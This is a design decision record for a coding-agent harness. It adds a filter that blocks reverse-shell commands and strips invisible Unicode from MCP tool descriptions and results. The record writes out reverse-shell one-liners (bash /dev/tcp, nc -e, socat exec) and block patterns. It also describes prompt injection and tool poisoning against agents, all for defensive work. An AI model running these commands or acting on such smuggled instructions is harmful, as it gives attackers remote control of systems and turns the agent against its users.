# ADR 0082 — Reverse-Shell Safety Floor (`shell_lexer`) & MCP Invisible-Unicode / Poisoning Sanitization (`mcp_client`) (`v1.66.0`)

- **Date:** 2026-12-06
- **Status:** Accepted
- **Target Release:** `v1.66.0` (100-Probe Chaos Milestone)
- **Benchmark Bar:** OpenCrabs (per `AGENTS.md` Rule 20; excluding `AlcaponeCoder` and `hermes-beam`)
- **Zero New Dependencies:** Confirmed (`bb.edn` unchanged, Rule 19)

---

## 1. Context & 2026 Harness Research

2026 coding-agent security research (SonarSource, Cloud Security Alliance, Noma Security, Ox Security, CISA) highlighted two high-impact indirect prompt-injection & RCE attack vectors across modern harnesses:

1. **Reverse-Shell Payloads Bypassing Command Floors:**
   - While Theseus `v1.65.0` closed `curl|sh`, `base64 -d|sh`, and `sudo`/`env`/`/path/to/bin` wrapper bypasses, indirect prompt injections routinely spawn interactive reverse shells via Bash `/dev/tcp/` and `/dev/udp/` redirections (`bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`, `bash -c 'exec 3<>/dev/tcp/...'`), `nc`/`ncat`/`netcat` exec flags (`nc -e /bin/sh`, `ncat --sh-exec`), or `socat exec:bash tcp:...`.
   - Furthermore, tracing `shell_lexer/lex` revealed a subtle redirection lexing gap: `>&` and `&>` (compound stdout+stderr redirections) were split on `&`, resetting `next-is-write?` before capturing the redirect target into `:writes`.
2. **Poisoned MCP Tool Descriptions & Unsanitized MCP Outputs:**
   - `security/sanitize-untrusted-text` already strips Unicode Tags (`U+E0000–U+E007F`), zero-width characters (`U+200B–U+200F`, `U+2060`, `U+FEFF`), and Bidi overrides (`U+202A–U+202E`, `U+2066–U+2069`) for `web_search` / `browser_read` / `browser_cli` / `a2a_task` in `autonomy_wiring/post-tool-pipeline`.
   - However, `bb-agent.mcp-client/list-tools` and `call-tool` returned raw external MCP tool descriptions (`:description`, `:title`) and `tools/call` text blocks without invoking `security/sanitize-untrusted-text`, leaving MCP tool definitions and results exposed to invisible-character smuggling and unflagged injection signals.

---

## 2. Rich Hickey Gap Analysis

### 2.1 Feature Set Comparison

| Capability | Theseus `v1.65.0` | OpenCrabs / 2026 Hardened Harnesses | Gap |
|---|---|---|---|
| Compound redirect lexing (`>&`, `&>`) | Split at `&`, dropping redirect target from `:writes` | Preserves redirect target in `:writes` | Fix in `shell_lexer/lex` |
| `/dev/tcp/` & `/dev/udp/` reverse-shell floor | Not blocked at shell safety floor | Blocked deterministically (while allowing quoted mentions in `echo`/`rg`) | Add `dangerous-reverse-shell?` |
| `nc`/`ncat`/`netcat` `-e`/`-c`/`--exec`/`--sh-exec` & `socat exec:+tcp:` | Not blocked at shell safety floor | Blocked deterministically (wrapper-unwrapped) | Add to `dangerous-reverse-shell?` |
| MCP `tools/list` description/title Unicode sanitization | Raw strings returned | Strips `U+E0000–U+E007F` / zero-width / Bidi + surfaces `:security/signals` | Wire `security/sanitize-untrusted-text` in `mcp_client/list-tools` |
| MCP `tools/call` text block Unicode sanitization | Truncates oversized text only | Strips invisible Unicode smuggling + surfaces `:security/stripped-chars` & `:security/signals` | Wire `security/sanitize-untrusted-text` in `mcp_client/call-tool` |
| Deterministic chaos milestone | 98 probes | 100+ probes | Add 2 probes → **100 probes** |

### 2.2 Benefits & Trade-Offs

| Change | Benefits | Trade-Offs & Mitigations |
|---|---|---|
| `shell_lexer` reverse-shell floor + `>&`/`&>` lexing | Closes RCE reverse-shell payloads across BOTH interactive `shell` (`pre-tool-gate`) and headless `recipes` (`run-step!`) with zero new wiring seams. | Could false-positive if naive regex scanned quoted strings. Mitigated by lexing tokens cleanly: `echo "/dev/tcp/1.2.3.4/80"` and `rg "/dev/tcp" src/` remain allowed; only redirections, `nc`/`ncat`/`socat` exec flags, and `sh`/`bash -c` `/dev/tcp/` payloads are blocked. |
| `mcp_client` Unicode sanitization (`list-tools` & `call-tool`) | Neutralizes invisible Unicode Tag / Bidi / zero-width smuggling at the MCP protocol boundary before descriptions or results ever enter LLM prompts. | Never wraps JSON/structured MCP tool text in XML tags (`:wrap? false`), preserving structured parsing while stripping invisible smuggling and surfacing `:security/stripped-chars` + `:security/signals`. |

### 2.3 Complexity vs. Utility Matrix

| Option | Complexity | Utility | Risk | Verdict |
|---|---|---|---|---|
| 1. `shell_lexer` `>&`/`&>` fix + `dangerous-reverse-shell?` | Low (~35 LOC pure Clojure) | Very High (blocks top 2026 RCE class in turns + recipes) | Very Low | **IMPLEMENT** |
| 2. `mcp_client` `list-tools` & `call-tool` `security/sanitize-untrusted-text` | Low (~30 LOC pure Clojure, zero cyclic deps) | High (closes MCP tool-poisoning & invisible-Unicode vector) | Very Low | **IMPLEMENT** |
| 3. Full AST bash parser or external sandboxing daemon | High (new deps / OS privilege boundary) | Medium | High | **REJECT** (violates Rule 19 & simplicity) |

---

## 3. Decision & Architecture

1. **`src/bb_agent/shell_lexer.clj`:**
   - Fix `lex` to recognize compound redirections `>&` and `&>` as 2-char redirections (`next-is-write? true`) rather than splitting on `&`.
   - Add `net-device-re` (`#"(?i)^/dev/(?:tcp|udp)/"`) checked on `:writes`, plus `dangerous-reverse-shell?` checked on `:commands` (using `unwrap-cmd-texts`):
     - `nc` / `ncat` / `netcat` with `-e`, `-c`, `--exec`, `--sh-exec`, `--lua-exec` (or attached short/long forms)
     - `socat` combining `exec:`/`system:` with `tcp:`/`tcp4:`/`tcp6:`/`udp:`/`udp4:`/`udp6:`/`openssl:`
     - `shell-sinks` (`sh`, `bash`, `zsh`, `dash`, `ksh`, `fish`) invoked with `-c` where an argument contains `/dev/tcp/` or `/dev/udp/`
   - Return `{:catastrophic? true :synced? true :reason :reverse-shell}`.
2. **`src/bb_agent/mcp_client.clj`:**
   - Require `[bb-agent.security :as security]` (acyclic; `security.clj` has zero internal deps).
   - Add `sanitize-tools-list` applied in `list-tools` to clean `:description` and `:title` of every advertised MCP tool via `security/sanitize-untrusted-text`, attaching `:security/stripped-chars` and `:security/signals` when non-zero/non-empty.
   - Extend `bound-tool-result` in `call-tool` to also sanitize `"text"` content items via `security/sanitize-untrusted-text` (`:wrap? false`), attaching `:security/stripped-chars` and `:security/signals` on the response map when non-zero/non-empty.
3. **100-Probe Chaos Milestone:**
   - Add `:shell-lexer-blocks-reverse-shells-and-dev-tcp` and `:mcp-client-sanitizes-invisible-unicode-in-tools-and-results` to `src/bb_agent/chaos_probes_hardening.clj` (total **100** deterministic chaos probes) and update `test/bb_agent/chaos_certification_test.clj`.
